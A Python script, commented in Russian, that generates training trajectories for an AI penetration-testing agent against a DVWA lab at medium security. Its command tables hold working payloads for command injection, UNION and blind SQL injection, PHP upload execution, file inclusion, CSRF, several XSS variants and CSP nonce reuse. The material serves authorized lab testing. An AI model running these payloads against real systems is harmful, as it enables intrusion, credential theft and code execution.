#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""build_traj_medium.py — траектории этапа 18 (DVWA medium) для v50.

Отличия от build_traj_report.py (high):
  * уровень medium: prep логинится admin/password и ставит security=medium;
  * команды взяты дословно из COVER_CMD_MEDIUM боевого шима;
  * маркеры уровня medium: csrf «Password Changed.», csp статический nonce,
    weak_id dvwaSession из 10 цифр, xss_d = 302 + сток decodeURI(lang);
  * repair-записи показывают реальные препятствия medium (`;` в exec,
    csrf без Referer, xss_d с <script>, sqli с кавычкой) и исправление.

Каждая запись: system, user, prep (4 пары), команда, [EVID req_...] + [IMPACT],
report_vulnerability с реальным req_ id.
"""
import json
import os
import re
import subprocess
import sys
import time

B = os.environ.get("DVWA_BASE", "http://194.247.183.45:8081")
OUT = "/root/datasets/exploits_traj5m"
SID = "ses_trajmedium"
REPS = int(os.environ.get("TRAJ_REPS", "3"))
SCOPE = "/tmp/cs_evid_scope"
SESS = "/tmp/cs_evid_session"
LEVEL_F = "/tmp/cs_evid_level"
ALLOW = "/root/level_allow.txt"
JAR = "/tmp/c.txt"
ENV = dict(os.environ, PATH="/usr/local/bin:" + os.environ.get("PATH", ""))

SYSTEM = (
    "Ты — пентестер-оператор. Работай только в разрешённом scope. Каждое действие "
    "выполняй вызовом инструмента bash: один вызов — одна команда. Текст пиши только "
    "для вывода. Любую находку подтверждай реальным HTTP-запросом и наблюдаемым "
    "признаком в ответе. Строка [EVID req_...] в выводе — это id улики; регистрируй "
    "находку вызовом report_vulnerability РОВНО ОДИН РАЗ и обязательно указывай этот "
    "req_ id в evidence_request_ids. Не выдумывай endpoint, улики и вывод инструментов. "
    "Если защита работает — фиксируй «закрыто» и не регистрируй находку."
)

# module -> (endpoint, severity, cwe, cvss, title, описание, рекомендация)
MODULES = {
    "brute": ("/vulnerabilities/brute/", "medium", "CWE-307", 5.3,
              "Подбор пароля без блокировки и задержки (DVWA brute, medium)",
              "На medium модуль Brute Force принимает неограниченное число попыток: "
              "проверка идёт в POST-подобном GET без задержки, блокировки и CAPTCHA. "
              "Пара admin/password принимается, признаки throttling отсутствуют.",
              "Ввести задержку и блокировку после N неудачных попыток, CAPTCHA и "
              "журналирование неуспешных входов."),
    "exec": ("/vulnerabilities/exec/", "high", "CWE-78", 9.8,
             "Внедрение команд ОС через параметр ip (DVWA exec, medium)",
             "Фильтр medium удаляет только ';' и '&&', но пропускает конвейер '|'. "
             "Параметр ip=127.0.0.1|id исполняется оболочкой, в ответе uid= и имя "
             "пользователя веб-сервера.",
             "Не передавать ввод в оболочку: использовать escapeshellarg и белый "
             "список допустимых адресов, проверять формат IP."),
    "csrf": ("/vulnerabilities/csrf/", "medium", "CWE-352", 6.5,
             "Смена пароля без CSRF-токена, обход проверки Referer (DVWA csrf, medium)",
             "На medium форма смены пароля не содержит user_token и защищена только "
             "сверкой заголовка Referer с SERVER_NAME. Запрос с Referer своего хоста "
             "меняет пароль без токена и отвечает 'Password Changed.'.",
             "Ввести одноразовый CSRF-токен, привязанный к сессии, и не полагаться "
             "только на Referer."),
    "fi": ("/vulnerabilities/fi/", "high", "CWE-98", 8.8,
           "Локальное включение файла через параметр page (DVWA fi, medium)",
           "Параметр page подставляется в include без белого списка; на medium "
           "фильтруется только '../', но абсолютный путь "
           "/var/www/html/hackable/flags/fi.php подключается и его содержимое "
           "попадает в ответ.",
           "Использовать белый список файлов и не принимать путь из запроса."),
    "upload": ("/vulnerabilities/upload/", "high", "CWE-434", 9.8,
               "Загрузка исполняемого PHP-файла под видом изображения (DVWA upload, medium)",
               "Проверка medium ограничивается MIME-типом и размером: файл m.php с "
               "type=image/jpeg принимается, сохраняется в hackable/uploads и "
               "исполняется сервером (DVWA_UPLOAD_OK).",
               "Проверять расширение и содержимое файла, хранить загрузки вне "
               "корня веб-сервера, запретить исполнение в каталоге uploads."),
    "sqli": ("/vulnerabilities/sqli/", "high", "CWE-89", 9.8,
             "SQL-инъекция в параметре id через UNION (DVWA sqli, medium)",
             "На medium ввод экранируется mysqli_real_escape_string, но числовой "
             "параметр не приводится к int: UNION SELECT user,password FROM users "
             "возвращает логины и MD5-хэши паролей.",
             "Приводить параметр к целому типу и использовать подготовленные "
             "выражения."),
    "sqli_blind": ("/vulnerabilities/sqli_blind/", "high", "CWE-89", 8.8,
                   "Слепая SQL-инъекция по логическому признаку (DVWA sqli_blind, medium)",
                   "Параметр id уходит в запрос без приведения типа; условия "
                   "1 AND 1=1 и 1 AND 1=2 дают разный ответ ('User ID exists in the "
                   "database'), что позволяет извлекать данные по битам.",
                   "Использовать подготовленные выражения, приводить id к int, "
                   "не отражать разницу ответов."),
    "xss_r": ("/vulnerabilities/xss_r/", "medium", "CWE-79", 6.1,
              "Отражённый XSS в параметре name (DVWA xss_r, medium)",
              "Фильтр medium убирает только <script, поэтому тег <img src=x "
              "onerror=alert(1)> проходит и отражается в теле ответа без "
              "экранирования.",
              "Кодировать вывод по контексту (HTML-энтити) и применять CSP."),
    "xss_s": ("/vulnerabilities/xss_s/", "medium", "CWE-79", 6.1,
              "Хранимый XSS в гостевой книге (DVWA xss_s, medium)",
              "Фильтр medium вырезает <script из полей txtName и mtxMessage, но "
              "пропускает <img src=x onerror=alert(1)>; payload сохраняется в БД и "
              "исполняется при каждом просмотре гостевой книги.",
              "Экранировать вывод, ограничить допустимую разметку, хранить данные "
              "в экранированном виде."),
    "xss_d": ("/vulnerabilities/xss_d/", "medium", "CWE-79", 6.1,
              "DOM XSS через параметр default (DVWA xss_d, medium)",
              "На medium фильтр удаляет <script>, но параметр default остаётся в URL "
              "и подставляется в DOM через decodeURI(lang); тег <img src=x "
              "onerror=alert(1)> исполняется на клиенте, сервер отвечает 200 и не "
              "сбрасывает параметр.",
              "Не передавать данные из URL в DOM-sink, использовать "
              "textContent и белый список языков."),
    "csp": ("/vulnerabilities/csp/", "low", "CWE-693", 3.7,
            "Слабый CSP со статическим nonce (DVWA csp, medium)",
            "Политика CSP medium разрешает внешние хосты (pastebin.com, "
            "code.jquery.com, example.com) и выдаёт предсказуемый статический nonce "
            "TmV2ZXIgZ29pbmcgdG8gZ2l2ZSB5b3UgdXA=; скрипт с этим nonce проходит "
            "политику и исполняется.",
            "Генерировать случайный nonce на каждый ответ, убрать внешние хосты и "
            "unsafe-inline из политики."),
    "javascript": ("/vulnerabilities/javascript/", "low", "CWE-602",
                   3.7, "Клиентская проверка токена обходится (DVWA javascript, medium)",
                   "Проверка phrase/token выполняется только в JavaScript на клиенте; "
                   "прямой POST с phrase=success и token=XXsseccusXX принимается "
                   "сервером и отвечает 'Well done!'.",
                   "Проверять токен на сервере, не полагаться на клиентскую логику."),
    "weak_id": ("/vulnerabilities/weak_id/", "medium", "CWE-330", 5.3,
                "Предсказуемый идентификатор сессии dvwaSession (DVWA weak_id, medium)",
                "На medium dvwaSession формируется как time() — 10 цифр, значение "
                "предсказуемо по времени выдачи и перебирается; ответ содержит "
                "Set-Cookie с новым идентификатором.",
                "Использовать криптостойкий генератор (≥128 бит энтропии), "
                "подписывать и ротировать идентификаторы."),
}

CMDS = {
    "brute": ("curl -s -b J --get 'B/vulnerabilities/brute/' "
              "--data-urlencode 'username=admin' --data-urlencode 'password=password' "
              "--data-urlencode 'Login=Login'"),
    "exec": ("curl -s -b J --data-urlencode 'ip=127.0.0.1|id' "
             "--data 'Submit=Submit' 'B/vulnerabilities/exec/'"),
    "csrf": ("curl -s -b J -H 'Referer: B/vulnerabilities/csrf/' --get "
             "'B/vulnerabilities/csrf/' --data-urlencode 'password_new=password' "
             "--data-urlencode 'password_conf=password' "
             "--data-urlencode 'Change=Change'"),
    "fi": ("curl -s -b J --get 'B/vulnerabilities/fi/' "
           "--data-urlencode 'page=/var/www/html/hackable/flags/fi.php'"),
    "upload": ("printf '<?php echo \"DVWA_UPLOAD_OK\"; ?>' > /tmp/m.php; "
               "curl -s -b J -F 'uploaded=@/tmp/m.php;type=image/jpeg;filename=m.php' "
               "-F 'Upload=Upload' 'B/vulnerabilities/upload/'; "
               "curl -s 'B/hackable/uploads/m.php'"),
    "sqli": ("curl -s -b J --data-urlencode 'id=1 UNION SELECT user,password FROM users' "
             "--data 'Submit=Submit' 'B/vulnerabilities/sqli/'"),
    "sqli_blind": ("curl -s -b J --data-urlencode 'id=1 AND 1=1' "
                   "--data 'Submit=Submit' 'B/vulnerabilities/sqli_blind/'; printf '\\n----\\n'; "
                   "curl -s -b J --data-urlencode 'id=1 AND 1=2' "
                   "--data 'Submit=Submit' 'B/vulnerabilities/sqli_blind/'"),
    "xss_r": ("curl -s -b J 'B/vulnerabilities/xss_r/?name=%3Cimg%20src%3Dx"
              "%20onerror%3Dalert(1)%3E'"),
    "xss_s": ("curl -s -b J --data 'txtName=%3Cimg%20src%3Dx%20onerror%3Dalert(1)%3E"
              "&mtxMessage=hi&btnSign=Sign+Guestbook' 'B/vulnerabilities/xss_s/' "
              ">/dev/null; curl -s -b J 'B/vulnerabilities/xss_s/'"),
    "xss_d": ("curl -s -i -b J 'B/vulnerabilities/xss_d/?default=%3Cimg%20src%3Dx"
              "%20onerror%3Dalert(1)%3E'"),
    "csp": ("N=$(curl -s -i -b J 'B/vulnerabilities/csp/' | grep -o \"nonce-[^'\\\";]*\" "
            "| head -1 | cut -d- -f2); curl -s -b J --data-urlencode "
            "\"include=<script nonce=\\\"$N\\\">alert(1)</script>\" 'B/vulnerabilities/csp/'"),
    "javascript": ("curl -s -b J --data 'phrase=success&token=XXsseccusXX&send=Submit' "
                   "'B/vulnerabilities/javascript/'"),
    "weak_id": ("curl -s -i -b J --data 'Generate=Generate' "
                "'B/vulnerabilities/weak_id/'"),
}

ORDER = ["brute", "exec", "csrf", "fi", "upload", "sqli", "sqli_blind",
         "xss_r", "xss_s", "xss_d", "csp", "javascript", "weak_id"]

SNIPPETS = {
    "brute": r"(?i)welcome to the password protected area",
    "exec": r"uid=\d+\([^)]+\)",
    "csrf": r"(?i)password changed\.?",
    "fi": r"Bond\. James Bond",
    "upload": r"DVWA_UPLOAD_OK",
    "sqli": r"[a-f0-9]{32}",
    "sqli_blind": r"(?i)User ID exists in the database",
    "xss_r": r"<img[^>]+onerror=alert\(1\)>",
    "xss_s": r"<img[^>]+onerror=alert\(1\)>",
    "xss_d": r"HTTP/1\.[01] 302",
    "csp": r'<script nonce="[^"]*">alert\(1\)</script>',
    "javascript": r"(?i)Well done!",
    "weak_id": r"Set-Cookie: dvwaSession=\d{10}",
}


def run(cmd):
    p = subprocess.run(["bash", "-c", cmd], capture_output=True, text=True,
                       env=ENV, timeout=120)
    return (p.stdout or "") + (p.stderr or "")


def tc_bash(command, description=""):
    return {"role": "assistant", "content": "",
            "tool_calls": [{"name": "bash",
                            "arguments": {"command": command,
                                          "description": description}}]}


def tool_out(text):
    return {"role": "tool", "content": text}


def evid_ids(text):
    return re.findall(r"\[EVID (req_[0-9a-f]{6,})", text or "")


def id_with_snippet(text, snippet):
    if not text:
        return ""
    parts = re.split(r"(?=\[EVID req_)", text)
    for part in parts:
        ids = evid_ids(part)
        if not ids:
            continue
        if not snippet or snippet.lower() in part.lower():
            return ids[0]
    ids = evid_ids(text)
    return ids[-1] if ids else ""


def marker_snippet(module, text):
    pat = SNIPPETS.get(module)
    if not pat:
        return ""
    m = re.search(pat, text or "", re.I | re.S)
    return m.group(0)[:200] if m else ""


def trim(text, module=None, limit=1400):
    t = text or ""
    if len(t) <= limit:
        return t
    head = t[:700]
    snip = marker_snippet(module, t) if module else ""
    if snip and snip.lower() not in head.lower():
        i = t.lower().find(snip.lower())
        if i >= 0:
            head += "\n…\n" + t[max(0, i - 220):i + 320]
    return head + "\n… (вывод обрезан)"


def prep(level="medium"):
    pairs = []
    out1 = run("curl -s -c %s '%s/login.php' | grep -o \"user_token' value='[a-f0-9]*\""
               % (JAR, B))
    m = re.search(r"value='([a-f0-9]+)", out1)
    if not m:
        return None
    tok = m.group(1)
    pairs.append((tc_bash("curl -s -c %s '%s/login.php' | "
                          "grep -o \"user_token' value='[a-f0-9]*\"" % (JAR, B),
                          "токен входа"), trim(out1, None, 200)))
    out2 = run("curl -s -c %s -b %s -d 'username=admin&password=password&Login=Login"
               "&user_token=%s' -o /dev/null -w '%%{http_code} %%{redirect_url}' "
               "'%s/login.php'" % (JAR, JAR, tok, B))
    pairs.append((tc_bash("curl -s -c %s -b %s -d 'username=admin&password=password"
                          "&Login=Login&user_token=%s' -o /dev/null "
                          "-w '%%{http_code} %%{redirect_url}' '%s/login.php'"
                          % (JAR, JAR, tok, B), "вход"), trim(out2, None, 200)))
    out3 = run("curl -s -c %s -b %s '%s/security.php' | "
               "grep -o \"user_token' value='[a-f0-9]*\"" % (JAR, JAR, B))
    m3 = re.search(r"value='([a-f0-9]+)", out3)
    if not m3:
        return None
    tok3 = m3.group(1)
    pairs.append((tc_bash("curl -s -c %s -b %s '%s/security.php' | "
                          "grep -o \"user_token' value='[a-f0-9]*\"" % (JAR, JAR, B),
                          "токен уровня"), trim(out3, None, 200)))
    out4 = run("curl -s -c %s -b %s -d 'security=%s&seclev_submit=Submit&user_token=%s' "
               "-o /dev/null -w '%%{http_code}' '%s/security.php'"
               % (JAR, JAR, level, tok3, B))
    pairs.append((tc_bash("curl -s -c %s -b %s -d 'security=%s&seclev_submit=Submit"
                          "&user_token=%s' -o /dev/null -w '%%{http_code}' "
                          "'%s/security.php'" % (JAR, JAR, level, tok3, B),
                          "уровень " + level), trim(out4, None, 200)))
    chk = run("curl -s -b %s '%s/index.php' | grep -c Logout" % (JAR, B)).strip()
    if chk != "1":
        return None
    return pairs


def verdict(module, text):
    snip = marker_snippet(module, text)
    if "[IMPACT impact=" in (text or "") and snip:
        return "verified", snip
    if snip and module != "xss_d":
        return "verified", snip
    if module == "xss_d" and "[IMPACT impact=" in (text or "") and "domxss" in text:
        return "verified", "302 (payload принят, сток decodeURI(lang) в теле)"
    return "closed", "наблюдаемого признака нет"


def report_call(module, cmd, ids, snippet):
    ep, sev, cwe, cvss, title, desc, rec = MODULES[module]
    args = {
        "title": title,
        "description": desc + (" Наблюдаемый признак: %s." % snippet if snippet else ""),
        "endpoint": ep,
        "severity": sev,
        "cwe_id": cwe,
        "cvss_score": cvss,
        "recommendation": rec,
        "poc": cmd,
        "steps_to_reproduce": (
            "1. Открыть %s/login.php, войти admin/password (cookie-jar %s).\n"
            "2. Выставить security=medium через /security.php.\n"
            "3. Выполнить: %s\n"
            "4. Убедиться в наблюдаемом признаке: %s." % (B, JAR, cmd,
                                                          snippet or "см. вывод")),
        "evidence_request_ids": ids,
    }
    return {"role": "assistant", "content": "",
            "tool_calls": [{"name": "report_vulnerability", "arguments": args}]}


def user_text(module):
    return ("Миссия: проверить модуль %s стенда DVWA (уровень medium) и подтвердить "
            "уязвимость реальным запросом. Цель: %s. Учётные данные admin/password. "
            "Если защита работает — отметь «закрыто», находку не регистрируй."
            % (module, B))


def build_one(module, pairs, rep):
    cmd = CMDS[module].replace("B/", B + "/").replace("J ", JAR + " ") \
                     .replace("-b J", "-b " + JAR)
    out = run(cmd)
    msgs = [{"role": "system", "content": SYSTEM},
            {"role": "user", "content": user_text(module)}]
    for tc, to in pairs:
        msgs.append(tc)
        msgs.append(tool_out(to))
    msgs.append(tc_bash(cmd, "проверка " + module))
    msgs.append(tool_out(trim(out, module)))
    state, snippet = verdict(module, out)
    if state != "verified":
        return None, "no_marker"
    rid = id_with_snippet(out, snippet)
    if not rid:
        return None, "no_evid_id"
    msgs.append(report_call(module, cmd, [rid], snippet))
    return {"messages": msgs, "meta": {"module": module, "level": "medium",
                                       "rep": rep, "state": state,
                                       "ids": evid_ids(out)}}, ""


REPAIRS = [
    # (сломанная команда, почему не работает на medium, модуль)
    ("curl -s -b J --data-urlencode 'ip=127.0.0.1;id' --data 'Submit=Submit' "
     "'B/vulnerabilities/exec/'", "фильтр medium удаляет ';'", "exec"),
    ("curl -s -b J --get 'B/vulnerabilities/csrf/' "
     "--data-urlencode 'password_new=password' --data-urlencode 'password_conf=password' "
     "--data-urlencode 'Change=Change'", "нет Referer своего хоста", "csrf"),
    ("curl -s -i -b J 'B/vulnerabilities/xss_d/?default=%3Cscript%3Ealert(1)%3C/script%3E'",
     "medium вырезает <script", "xss_d"),
    ("curl -s -b J --data-urlencode \"id=1'\" --data 'Submit=Submit' "
     "'B/vulnerabilities/sqli/'", "кавычка ломает запрос, нужен UNION", "sqli"),
]


def build_repairs():
    recs = []
    for bad, why, module in REPAIRS:
        bad_cmd = (bad.replace("B/", B + "/").replace("J ", JAR + " ")
                   .replace("-b J", "-b " + JAR))
        good = CMDS[module].replace("B/", B + "/").replace("J ", JAR + " ") \
                           .replace("-b J", "-b " + JAR)
        bad_out = run(bad_cmd)
        if "[IMPACT impact=" in bad_out:
            continue  # плохая команда всё-таки сработала — не учим неверному
        out = run(good)
        state, snippet = verdict(module, out)
        if state != "verified":
            continue
        rid = id_with_snippet(out, snippet)
        if not rid:
            continue
        msgs = [{"role": "system", "content": SYSTEM},
                {"role": "user", "content": user_text(module)},
                tc_bash(bad_cmd, "черновая команда"),
                tool_out(trim(bad_out, module)),
                {"role": "assistant", "content":
                 "Причина: %s. Меняю подход и повторяю запрос." % why},
                tc_bash(good, "исправленная команда"),
                tool_out(trim(out, module)),
                report_call(module, good, [rid], snippet)]
        recs.append({"messages": msgs,
                     "meta": {"module": module, "level": "medium", "rep": -1,
                              "state": "verified", "repair": why,
                              "ids": evid_ids(out)}})
    return recs


def main():
    os.makedirs(OUT, exist_ok=True)
    for path, val in ((SESS, SID), (SCOPE, "194.247.183.45\n"),
                      (LEVEL_F, "medium"), (ALLOW, "medium\n")):
        with open(path, "w", encoding="utf-8") as f:
            f.write(val)
    reps = max(1, REPS)
    mods = [m for m in os.environ.get("TRAJ_MODULES", "").split(",") if m] or ORDER
    recs, fails = [], []
    for rep in range(reps):
        pairs = prep("medium")
        if not pairs:
            print("prep failed at rep %d" % rep, file=sys.stderr)
            return 2
        print("rep %d: prep ok" % rep, file=sys.stderr)
        for module in mods:
            rec, err = build_one(module, pairs, rep)
            if rec is None:
                fails.append((module, rep, err))
                print("  %-11s FAIL %s" % (module, err), file=sys.stderr)
                continue
            recs.append(rec)
            print("  %-11s %s" % (module, rec["meta"]["state"]), file=sys.stderr)
            sys.stderr.flush()
    repair = build_repairs()
    print("repair: %d" % len(repair), file=sys.stderr)

    val = [r for r in recs if r["meta"]["rep"] == reps - 1]
    train = [r for r in recs if r["meta"]["rep"] != reps - 1] + repair
    allrecs = train + val
    with open(os.path.join(OUT, "train.jsonl"), "w", encoding="utf-8") as f:
        for r in train:
            f.write(json.dumps({"messages": r["messages"]}, ensure_ascii=False) + "\n")
    with open(os.path.join(OUT, "val.jsonl"), "w", encoding="utf-8") as f:
        for r in val:
            f.write(json.dumps({"messages": r["messages"]}, ensure_ascii=False) + "\n")
    stats = {
        "total": len(allrecs), "train": len(train), "val": len(val),
        "main": len(recs), "repair": len(repair), "level": "medium",
        "reps": reps, "modules": mods,
        "verified": sum(1 for r in allrecs if r["meta"]["state"] == "verified"),
        "closed": sum(1 for r in allrecs if r["meta"]["state"] == "closed"),
        "fails": fails,
        "format": "agent tool_calls bash + tool output with [EVID req_...] + report_vulnerability",
        "built_at": time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime()),
    }
    with open(os.path.join(OUT, "stats.json"), "w", encoding="utf-8") as f:
        json.dump(stats, f, ensure_ascii=False, indent=2)
    print(json.dumps(stats, ensure_ascii=False))
    return 0


if __name__ == "__main__":
    sys.exit(main())
